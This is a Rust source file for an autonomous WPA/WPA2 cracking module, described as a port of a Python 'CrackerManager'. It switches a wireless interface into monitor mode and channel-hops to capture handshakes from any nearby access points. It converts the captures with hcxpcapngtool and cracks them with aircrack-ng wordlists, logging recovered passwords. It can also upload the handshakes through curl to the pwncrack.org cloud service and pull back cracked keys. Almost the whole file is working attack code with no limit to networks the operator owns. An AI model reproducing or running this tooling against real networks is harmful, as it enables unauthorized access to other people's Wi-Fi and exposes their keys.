//! WPA/WPA2 handshake capture + cracking — Rust port of src/cracker.py.
//!
//! Stage 2 of the single-binary migration (docs/ARCHITECTURE_RUST_PORT.md).
//! Behaviour-preserving port of CrackerManager: tool resolution, monitor-mode
//! capability gate, time-sliced passive capture windows (monitor vif with a
//! type-switch fallback), hcxpcapngtool conversion, local aircrack-ng cracking,
//! and the optional pwncrack.org cloud path. State persists to workdir/state.json
//! in the SAME shape as the Python version, so the two are interchangeable.
//!
//! Differences from Python, by necessity (not behaviour): the cloud HTTP path
//! shells out to `curl` (Rust std has no HTTP; keeps the binary lean, no HTTP
//! crate) and is gated on PWN_PWNCRACK_KEY + curl being present. MAC/key parsing
//! is done without the regex crate.

use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};
use tokio::process::Command;
use tokio::time::{sleep, timeout};

const DEFAULT_INTERVAL: u64 = 900; // 15 min between windows
const FIRST_WINDOW_DELAY: u64 = 60;
const DEFAULT_CAPTURE_SECONDS: u64 = 90;
const MAX_BSSIDS_PER_WINDOW: usize = 3;
const AIRCRACK_TIMEOUT: u64 = 120;
const UPLOAD_URL: &str = "https://pwncrack.org/upload_handshake";
const POTFILE_URL: &str = "https://pwncrack.org/download_potfile_script";

fn now_ts() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

fn env_or<T: std::str::FromStr>(key: &str, default: T) -> T {
    std::env::var(key).ok().and_then(|v| v.parse().ok()).unwrap_or(default)
}

/// Resolve the first existing binary: absolute candidates as-is, bare names via PATH.
fn resolve(names: &[&str]) -> Option<String> {
    for n in names {
        if Path::new(n).is_absolute() {
            if Path::new(n).exists() { return Some((*n).to_string()); }
        } else if let Ok(path) = std::env::var("PATH") {
            for dir in path.split(':') {
                let p = Path::new(dir).join(n);
                if p.exists() { return Some(p.to_string_lossy().into_owned()); }
            }
        }
    }
    None
}

#[derive(Debug, Default, Clone)]
struct Tools {
    aircrack: Option<String>,
    airodump: Option<String>,
    hcx: Option<String>,
    iw: Option<String>,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
struct Cracked {
    bssid: String,
    pw: String,
    ts: u64,
    src: String,
    cap: String,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
struct CrackState {
    #[serde(default)] hs_total: u64,
    #[serde(default)] key_total: u64,
    #[serde(default)] windows: u64,
    #[serde(default)] last_capture_ts: u64,
    #[serde(default)] last_crack_ts: u64,
    #[serde(default)] last_window_start_ts: u64,
    #[serde(default)] last_channel: u64,
    #[serde(default)] started_ts: u64,
    #[serde(default)] cracked: Vec<Cracked>,
    #[serde(default)] uploads: Vec<String>,
}

impl Default for CrackState {
    fn default() -> Self {
        Self {
            hs_total: 0, key_total: 0, windows: 0, last_capture_ts: 0,
            last_crack_ts: 0, last_window_start_ts: 0, last_channel: 0,
            started_ts: now_ts(), cracked: Vec::new(), uploads: Vec::new(),
        }
    }
}

pub struct CrackerManager {
    iface: String,
    workdir: String,
    wordlist_dir: String,
    capture_seconds: u64,
    interval: u64,
    cloud_key: String,
    tools: Tools,
    enabled: bool,
    monitor_ok: Option<bool>,
    mon_warned: bool,
    busy: bool,
    state: CrackState,
}

impl CrackerManager {
    pub fn new(iface: &str, workdir: &str, wordlist_dir: &str) -> Self {
        let tools = Tools {
            aircrack: resolve(&["/usr/bin/aircrack-ng", "aircrack-ng"]),
            airodump: resolve(&["/usr/sbin/airodump-ng", "airodump-ng"]),
            hcx: resolve(&["/usr/bin/hcxpcapngtool", "hcxpcapngtool"]),
            iw: resolve(&["/usr/sbin/iw", "iw"]),
        };
        let enabled = tools.aircrack.is_some() && tools.airodump.is_some() && tools.hcx.is_some();
        let _ = std::fs::create_dir_all(workdir);
        Self {
            iface: iface.to_string(),
            workdir: workdir.to_string(),
            wordlist_dir: wordlist_dir.to_string(),
            capture_seconds: env_or("PWN_CAPTURE_SECONDS", DEFAULT_CAPTURE_SECONDS),
            interval: env_or("PWN_CRACK_INTERVAL", DEFAULT_INTERVAL),
            cloud_key: std::env::var("PWN_PWNCRACK_KEY").unwrap_or_default(),
            tools,
            enabled,
            monitor_ok: None,
            mon_warned: false,
            busy: false,
            state: CrackState::default(),
        }
    }

    fn state_file(&self) -> PathBuf { Path::new(&self.workdir).join("state.json") }

    pub fn load_state(&mut self) {
        let f = self.state_file();
        if let Ok(s) = std::fs::read_to_string(&f) {
            match serde_json::from_str::<CrackState>(&s) {
                Ok(st) => {
                    self.state = st;
                    log(format!("Cracker state loaded: {}HS {}KEY over {} window(s)",
                        self.state.hs_total, self.state.key_total, self.state.windows));
                }
                Err(e) => log(format!("Failed to load cracker state: {}", e)),
            }
        }
    }

    pub fn save_state(&self) {
        match serde_json::to_string_pretty(&self.state) {
            Ok(s) => { let _ = std::fs::write(self.state_file(), s); }
            Err(e) => log(format!("Failed to save cracker state: {}", e)),
        }
    }

    pub fn wordlists(&self) -> Vec<PathBuf> {
        let mut v: Vec<PathBuf> = match std::fs::read_dir(&self.wordlist_dir) {
            Ok(rd) => rd.filter_map(|e| e.ok().map(|e| e.path()))
                .filter(|p| p.extension().map(|x| x == "txt").unwrap_or(false))
                .collect(),
            Err(_) => Vec::new(),
        };
        v.sort();
        v
    }

    pub fn busy(&self) -> bool { self.busy }

    /// True when the iface's phy advertises monitor mode (iw list).
    async fn check_monitor_support(&self) -> bool {
        let iw = match &self.tools.iw { Some(i) => i, None => return false };
        let (_, info) = run_cmd(iw, &["dev", &self.iface, "info"], Duration::from_secs(10)).await;
        let phy = match info.split("wiphy ").nth(1).and_then(|s| s.split_whitespace().next()) {
            Some(p) => p.to_string(),
            None => return false,
        };
        let (_, list) = run_cmd(iw, &["list"], Duration::from_secs(15)).await;
        for part in list.split("Wiphy phy").skip(1) {
            let num = part.split(':').next().unwrap_or("").trim();
            if num != phy { continue; }
            // within this phy block, look at the "Supported interface modes" section
            if let Some(modes) = part.split("Supported interface modes:").nth(1) {
                // stop at the next blank-ish section; a simple contains is enough
                let section: String = modes.lines()
                    .take_while(|l| l.contains('*') || l.trim().is_empty() || l.starts_with('\t'))
                    .collect::<Vec<_>>().join("\n");
                return section.contains("* monitor");
            }
            return false;
        }
        false
    }

    async fn ensure_monitor_checked(&mut self) {
        if self.monitor_ok.is_none() {
            self.monitor_ok = Some(self.check_monitor_support().await);
        }
    }

    pub async fn capability_summary(&mut self) -> String {
        self.ensure_monitor_checked().await;
        let wl = self.wordlists();
        let backend = if !self.enabled { "disabled" }
            else if !self.cloud_key.is_empty() { "local+cloud" } else { "local" };
        let mon = match self.monitor_ok { Some(true) => "monitor-mode", Some(false) => "NO-MONITOR-HW", None => "unknown" };
        let m = |o: &Option<String>| o.clone().unwrap_or_else(|| "MISSING".into());
        format!("Cracker: enabled={} monitor={} backend={} aircrack={} airodump={} hcx={} iw={} wordlists={}{}",
            self.enabled, mon, backend, m(&self.tools.aircrack), m(&self.tools.airodump),
            m(&self.tools.hcx), m(&self.tools.iw), wl.len(),
            if wl.is_empty() { " (NO WORDLISTS — seed wordlists/*.txt)" } else { "" })
    }

    /// CRK display line, or None when not ready (orchestrator falls back).
    pub fn format_status(&self) -> Option<String> {
        if !self.enabled || self.wordlists().is_empty() || self.monitor_ok == Some(false) {
            return None;
        }
        let st = &self.state;
        if self.busy {
            return Some(truncate(&format!("CRK CAPTCH ch{}", st.last_channel), 22));
        }
        let tnote = if st.last_capture_ts > 0 {
            let mins = (now_ts().saturating_sub(st.last_capture_ts)) / 60;
            if mins < 100 { format!(" t{}m", mins) } else { " t>99m".to_string() }
        } else { String::new() };
        if st.windows == 0 {
            return Some(truncate(&format!("CRK ARMED wl:{}", self.wordlists().len()), 22));
        }
        Some(truncate(&format!("CRK {}KEY {}HS{}", st.key_total, st.hs_total, tnote), 22))
    }

    pub async fn maybe_window_due(&mut self) -> bool {
        if !self.enabled || self.wordlists().is_empty() || self.busy { return false; }
        self.ensure_monitor_checked().await;
        if self.monitor_ok == Some(false) {
            if !self.mon_warned {
                self.mon_warned = true;
                log(format!("{} phy has no monitor mode — capture windows disabled; install \
                    nexmon on Kali (docs/NEXMON_MONITOR_MODE.md) for onboard monitor, or attach \
                    a USB monitor-mode adapter (set PWN_CRACK_IFACE)", self.iface));
            }
            return false;
        }
        let now = now_ts();
        let last = self.state.last_capture_ts.max(self.state.last_window_start_ts);
        let first_due = self.state.started_ts + FIRST_WINDOW_DELAY;
        if last == 0 { now >= first_due } else { now >= last + self.interval }
    }

    /// Run one capture+crack window inline. Mirrors _run_window.
    pub async fn run_window(&mut self) {
        self.busy = true;
        self.state.last_window_start_ts = now_ts();
        self.save_state();
        let r = self.run_window_inner().await;
        if let Err(e) = r { log(format!("Crack window failed: {}", e)); }
        self.busy = false;
        self.save_state();
    }

    async fn run_window_inner(&mut self) -> Result<(), String> {
        let wls = self.wordlists();
        let ch = (self.state.last_channel % 13) + 1;
        self.state.last_channel = ch;
        self.state.windows += 1;
        log(format!("=== CRACK WINDOW #{}: channel {}, {}s passive capture ===",
            self.state.windows, ch, self.capture_seconds));

        let caps = self.capture(ch as u16).await;
        if caps.is_empty() { log("Window produced no capture files"); return Ok(()); }

        // Count handshake candidates via hcxpcapngtool.
        let mut hashes_by_cap: Vec<(PathBuf, Vec<String>)> = Vec::new();
        let mut hs_new = 0u64;
        for cap in &caps {
            let hc = self.convert(cap).await;
            hs_new += hc.len() as u64;
            if !hc.is_empty() { hashes_by_cap.push((cap.clone(), hc)); }
        }
        self.state.hs_total += hs_new;
        self.state.last_capture_ts = now_ts();
        log(format!("Window captured {} handshake candidate(s)", hs_new));

        // BSSIDs worth attacking (AP MAC from converted hashes).
        let mut bssids: Vec<String> = Vec::new();
        'outer: for (_, hc) in &hashes_by_cap {
            for line in hc {
                for mac in find_macs(line) {
                    if !bssids.contains(&mac) { bssids.push(mac); }
                    if bssids.len() >= MAX_BSSIDS_PER_WINDOW { break 'outer; }
                }
            }
        }

        let mut keys_new = 0u64;
        for bssid in &bssids {
            if let Some((cap, _)) = hashes_by_cap.iter()
                .find(|(_, hc)| hc.iter().any(|l| l.contains(bssid)))
            {
                let found = self.crack_local(cap, bssid, &wls).await;
                keys_new += found.len() as u64;
            }
        }
        if !self.cloud_key.is_empty() && !hashes_by_cap.is_empty() {
            keys_new += self.crack_cloud(&hashes_by_cap).await;
        }
        self.state.key_total += keys_new;
        self.state.last_crack_ts = now_ts();
        log(format!("Window complete: +{}HS +{}KEY (totals {}HS {}KEY)",
            hs_new, keys_new, self.state.hs_total, self.state.key_total));
        Ok(())
    }

    async fn capture(&self, channel: u16) -> Vec<PathBuf> {
        let dump = match &self.tools.airodump { Some(d) => d.clone(), None => return vec![] };
        let iw = self.tools.iw.clone().unwrap_or_default();
        let prefix = Path::new(&self.workdir)
            .join(format!("cap_{}.ch{:02}", chrono::Local::now().format("%Y%m%d_%H%M%S"), channel));
        let prefix_s = prefix.to_string_lossy().into_owned();

        let mon = self.monitor_iface(channel).await;
        let (cap_iface, is_vif) = match mon { Some(m) => m, None => return vec![] };

        let mut child = match Command::new(&dump)
            .args([&cap_iface, "--channel", &channel.to_string(), "-w", &prefix_s,
                   "--write-interval", "30", "-q"])
            .stdout(Stdio::null()).stderr(Stdio::null()).spawn()
        {
            Ok(c) => c,
            Err(e) => { log(format!("airodump spawn failed: {}", e)); return vec![]; }
        };
        sleep(Duration::from_secs(self.capture_seconds)).await;
        if let Some(pid) = child.id() {
            unsafe { libc::kill(pid as i32, libc::SIGINT); } // graceful flush
        }
        if timeout(Duration::from_secs(20), child.wait()).await.is_err() {
            let _ = child.kill().await;
        }

        if is_vif {
            run_cmd(&iw, &["dev", &cap_iface, "del"], Duration::from_secs(15)).await;
        } else {
            self.restore().await;
        }

        let mut caps: Vec<PathBuf> = Vec::new();
        if let Ok(rd) = std::fs::read_dir(&self.workdir) {
            let base = prefix.file_name().unwrap().to_string_lossy().into_owned();
            for e in rd.flatten() {
                let p = e.path();
                let name = p.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
                let ext_ok = name.ends_with(".cap") || name.ends_with(".pcap");
                if name.starts_with(&base) && ext_ok
                    && std::fs::metadata(&p).map(|m| m.len() > 200).unwrap_or(false)
                {
                    caps.push(p);
                }
            }
        }
        caps.sort();
        log(format!("Capture window done: {} file(s)", caps.len()));
        caps
    }

    async fn monitor_iface(&self, channel: u16) -> Option<(String, bool)> {
        let iw = self.tools.iw.clone()?;
        let mon_name = format!("{}mon", self.iface);
        let ch = channel.to_string();
        run_cmd(&iw, &["dev", &mon_name, "del"], Duration::from_secs(10)).await; // clean stale vif
        let (rc, out) = run_cmd(&iw, &["dev", &self.iface, "interface", "add", &mon_name,
            "type", "monitor"], Duration::from_secs(15)).await;
        if rc == 0 {
            let (rc2, out2) = run_cmd(&iw, &["dev", &mon_name, "set", "channel", &ch], Duration::from_secs(10)).await;
            if rc2 == 0 {
                log(format!("monitor vif {} ready on channel {}", mon_name, channel));
                return Some((mon_name, true));
            }
            log(format!("vif channel {} failed (rc={}: {}) — switch path", channel, rc2, tail(&out2, 200)));
        } else {
            log(format!("monitor vif creation failed (rc={}: {}) — switch path", rc, tail(&out, 200)));
        }
        // fallback: type-switch the managed iface (NM released, verified)
        run_cmd(&iw, &["dev", &mon_name, "del"], Duration::from_secs(10)).await;
        run_cmd("nmcli", &["dev", "disconnect", &self.iface], Duration::from_secs(20)).await;
        run_cmd("nmcli", &["dev", "set", &self.iface, "managed", "no"], Duration::from_secs(10)).await;
        run_cmd("ip", &["link", "set", &self.iface, "down"], Duration::from_secs(10)).await;
        let mut switched = false;
        for attempt in 1..=3 {
            let (rc, out) = run_cmd(&iw, &["dev", &self.iface, "set", "type", "monitor"], Duration::from_secs(15)).await;
            if rc == 0 { switched = true; break; }
            log(format!("iw monitor switch attempt {} failed (rc={}: {})", attempt, rc, tail(&out, 200)));
            sleep(Duration::from_secs(2)).await;
        }
        if !switched {
            log("iw monitor switch failed after 3 attempts — aborting window");
            self.restore().await;
            return None;
        }
        let (_, info) = run_cmd(&iw, &["dev", &self.iface, "info"], Duration::from_secs(10)).await;
        if !info.contains("monitor") {
            log("iface not in monitor mode after switch — aborting");
            self.restore().await;
            return None;
        }
        run_cmd("ip", &["link", "set", &self.iface, "up"], Duration::from_secs(10)).await;
        run_cmd(&iw, &["dev", &self.iface, "set", "channel", &ch], Duration::from_secs(10)).await;
        Some((self.iface.clone(), false))
    }

    async fn restore(&self) {
        let iw = self.tools.iw.clone().unwrap_or_default();
        run_cmd("ip", &["link", "set", &self.iface, "down"], Duration::from_secs(10)).await;
        run_cmd(&iw, &["dev", &self.iface, "set", "type", "managed"], Duration::from_secs(15)).await;
        run_cmd("ip", &["link", "set", &self.iface, "up"], Duration::from_secs(10)).await;
        run_cmd("nmcli", &["dev", "set", &self.iface, "managed", "yes"], Duration::from_secs(10)).await;
        run_cmd("nmcli", &["dev", "connect", &self.iface], Duration::from_secs(30)).await;
        for _ in 0..4 {
            let (_, st) = run_cmd("nmcli", &["-t", "-f", "DEVICE,STATE", "dev", "status"], Duration::from_secs(10)).await;
            for line in st.lines() {
                if line.starts_with(&format!("{}:", self.iface)) && line.contains("connected") {
                    log(format!("iface {} restored to managed+connected", self.iface));
                    return;
                }
            }
            sleep(Duration::from_secs(5)).await;
        }
        log(format!("iface {} NOT verified connected after window — NM autoconnect will retry", self.iface));
    }

    async fn convert(&self, cap: &Path) -> Vec<String> {
        let hcx = match &self.tools.hcx { Some(h) => h, None => return vec![] };
        let hc_path = format!("{}.22000", cap.to_string_lossy());
        run_cmd(hcx, &["-o", &hc_path, &cap.to_string_lossy()], Duration::from_secs(90)).await;
        std::fs::read_to_string(&hc_path)
            .map(|s| s.lines().map(|l| l.trim().to_string()).filter(|l| !l.is_empty()).collect())
            .unwrap_or_default()
    }

    async fn crack_local(&mut self, cap: &Path, bssid: &str, wls: &[PathBuf]) -> Vec<String> {
        let aircrack = match &self.tools.aircrack { Some(a) => a.clone(), None => return vec![] };
        let joined = wls.iter().map(|p| p.to_string_lossy().into_owned()).collect::<Vec<_>>().join(",");
        let keyfile = format!("{}.cracked", cap.to_string_lossy());
        let cap_s = cap.to_string_lossy().into_owned();
        let (_, out) = run_cmd(&aircrack,
            &["-w", &joined, "-l", &keyfile, "-q", "-b", bssid, &cap_s],
            Duration::from_secs(AIRCRACK_TIMEOUT)).await;
        let mut found = parse_keys(&out);
        if let Ok(s) = std::fs::read_to_string(&keyfile) {
            for line in s.lines() {
                let line = line.trim();
                if line.is_empty() { continue; }
                let pw = line.rsplit('*').next().unwrap_or("").trim().to_string();
                if !pw.is_empty() && !found.contains(&pw) { found.push(pw); }
            }
        }
        let capname = cap.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
        for pw in &found {
            self.state.cracked.push(Cracked {
                bssid: bssid.to_string(), pw: pw.clone(), ts: now_ts(),
                src: "aircrack".into(), cap: capname.clone(),
            });
            log(format!("*** KEY FOUND {} for {} (aircrack) ***", pw, bssid));
        }
        found
    }

    async fn crack_cloud(&mut self, hashes_by_cap: &[(PathBuf, Vec<String>)]) -> u64 {
        if resolve(&["/usr/bin/curl", "curl"]).is_none() {
            log("cloud crack skipped: curl not present");
            return 0;
        }
        let mut uploaded: std::collections::BTreeSet<String> = self.state.uploads.iter().cloned().collect();
        for (cap, hc) in hashes_by_cap {
            let base = cap.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
            if uploaded.contains(&base) || hc.is_empty() { continue; }
            if self.upload(&base, hc).await {
                uploaded.insert(base);
                self.state.uploads = uploaded.iter().cloned().collect();
            }
        }
        if uploaded.is_empty() { return 0; }
        let mut found = 0u64;
        if let Some(pot) = self.download_potfile().await {
            for line in pot.lines() {
                let macs = find_macs(line);
                if macs.is_empty() { continue; }
                let bssid = &macs[0];
                let pw = line.trim().rsplit([':', '*']).next().unwrap_or("").trim().to_string();
                if pw.is_empty() { continue; }
                let already = self.state.cracked.iter().any(|c| &c.bssid == bssid);
                if !already {
                    self.state.cracked.push(Cracked {
                        bssid: bssid.clone(), pw: pw.clone(), ts: now_ts(),
                        src: "pwncrack".into(), cap: "cloud".into(),
                    });
                    found += 1;
                    log(format!("*** CLOUD KEY {} for {} (pwncrack potfile) ***", pw, bssid));
                }
            }
        }
        found
    }

    async fn upload(&self, name: &str, hc: &[String]) -> bool {
        let tmp = Path::new(&self.workdir).join("upload.hc22000");
        if std::fs::write(&tmp, hc.join("\n")).is_err() { return false; }
        let (rc, out) = run_cmd("curl", &[
            "-s", "-S", "--max-time", "30",
            "-F", &format!("handshake=@{};type=text/plain;filename=combined.hc22000", tmp.to_string_lossy()),
            "--form-string", &format!("key={}", self.cloud_key),
            UPLOAD_URL,
        ], Duration::from_secs(35)).await;
        log(format!("pwncrack upload {} -> rc={} {}", name, rc, tail(&out, 120)));
        rc == 0
    }

    async fn download_potfile(&self) -> Option<String> {
        let url = format!("{}?key={}", POTFILE_URL, urlencode(&self.cloud_key));
        let (rc, out) = run_cmd("curl", &["-s", "-S", "--max-time", "30", &url], Duration::from_secs(35)).await;
        if rc != 0 { log(format!("pwncrack potfile download failed: {}", tail(&out, 120))); return None; }
        let _ = std::fs::write(Path::new(&self.workdir).join("cracked.pwncrack.potfile"), &out);
        Some(out)
    }
}

// ----------------------------------------------------------- free helpers

fn log(msg: impl AsRef<str>) {
    println!("{} [cracker] {}", chrono::Local::now().format("%Y-%m-%d %H:%M:%S"), msg.as_ref());
}

fn truncate(s: &str, n: usize) -> String {
    if s.chars().count() <= n { s.to_string() } else { s.chars().take(n).collect() }
}

fn tail(s: &str, n: usize) -> String {
    let c: Vec<char> = s.chars().collect();
    if c.len() <= n { s.to_string() } else { c[c.len() - n..].iter().collect() }
}

fn urlencode(s: &str) -> String {
    s.bytes().map(|b| match b {
        b'A'..=b'Z' | b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_' | b'.' | b'~' => (b as char).to_string(),
        _ => format!("%{:02X}", b),
    }).collect()
}

/// Find colon-form MACs in a string (equivalent to the Python MAC_RE.findall).
fn find_macs(s: &str) -> Vec<String> {
    let b = s.as_bytes();
    let mut out = Vec::new();
    let mut i = 0;
    while i + 17 <= b.len() {
        let mut ok = true;
        for j in 0..17 {
            let c = b[i + j];
            let valid = if j % 3 == 2 { c == b':' } else { c.is_ascii_hexdigit() };
            if !valid { ok = false; break; }
        }
        if ok { out.push(s[i..i + 17].to_string()); i += 17; } else { i += 1; }
    }
    out
}

/// Extract passwords from aircrack output: "KEY <pw> found" (non-greedy, ci).
fn parse_keys(output: &str) -> Vec<String> {
    let lower = output.to_lowercase();
    let mut out: Vec<String> = Vec::new();
    let mut from = 0;
    while let Some(k) = lower[from..].find("key") {
        let kpos = from + k + 3;
        // skip whitespace after KEY
        let rest = &output[kpos..];
        let rest_l = &lower[kpos..];
        if let Some(fpos) = rest_l.find("found") {
            let mid = rest[..fpos].trim();
            if !mid.is_empty() && !out.contains(&mid.to_string()) {
                out.push(mid.to_string());
            }
            from = kpos + fpos + 5;
        } else {
            break;
        }
    }
    out
}

async fn run_cmd(prog: &str, args: &[&str], to: Duration) -> (i32, String) {
    if prog.is_empty() { return (-1, "no binary".into()); }
    let child = Command::new(prog).args(args)
        .stdout(Stdio::piped()).stderr(Stdio::piped())
        .spawn();
    let child = match child { Ok(c) => c, Err(e) => return (-1, e.to_string()) };
    match timeout(to, child.wait_with_output()).await {
        Ok(Ok(o)) => {
            let mut s = String::from_utf8_lossy(&o.stdout).into_owned();
            s.push_str(&String::from_utf8_lossy(&o.stderr));
            (o.status.code().unwrap_or(-1), s)
        }
        Ok(Err(e)) => (-1, e.to_string()),
        Err(_) => (-1, "timeout".into()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn finds_colon_macs_only() {
        assert_eq!(find_macs("bssid AA:BB:CC:DD:EE:FF here"), vec!["AA:BB:CC:DD:EE:FF"]);
        // hc22000 colon-less MACs are NOT matched (matches Python MAC_RE behaviour)
        assert!(find_macs("WPA*02*aabbccddeeff*112233445566").is_empty());
        let two = find_macs("11:22:33:44:55:66 and 77:88:99:aa:bb:cc");
        assert_eq!(two.len(), 2);
    }

    #[test]
    fn parses_key_found_lines() {
        let out = "Reading packets\nKEY hunter2 found!\ndone";
        assert_eq!(parse_keys(out), vec!["hunter2"]);
        assert!(parse_keys("no keys here").is_empty());
    }

    #[test]
    fn urlencodes_reserved() {
        assert_eq!(urlencode("a b/c"), "a%20b%2Fc");
        assert_eq!(urlencode("safe-_.~"), "safe-_.~");
    }

    #[test]
    fn truncates_to_width() {
        assert_eq!(truncate("CRK 1KEY 2HS", 22), "CRK 1KEY 2HS");
        assert_eq!(truncate("0123456789abcdefghijklmnop", 22).chars().count(), 22);
    }

    #[test]
    fn state_roundtrips_python_shape() {
        let st = CrackState { hs_total: 3, key_total: 1, windows: 2, ..CrackState::default() };
        let v: serde_json::Value = serde_json::to_value(&st).unwrap();
        let obj = v.as_object().unwrap();
        for k in ["hs_total","key_total","windows","last_capture_ts","last_crack_ts",
                  "last_window_start_ts","last_channel","started_ts","cracked","uploads"] {
            assert!(obj.contains_key(k), "missing {}", k);
        }
    }
}
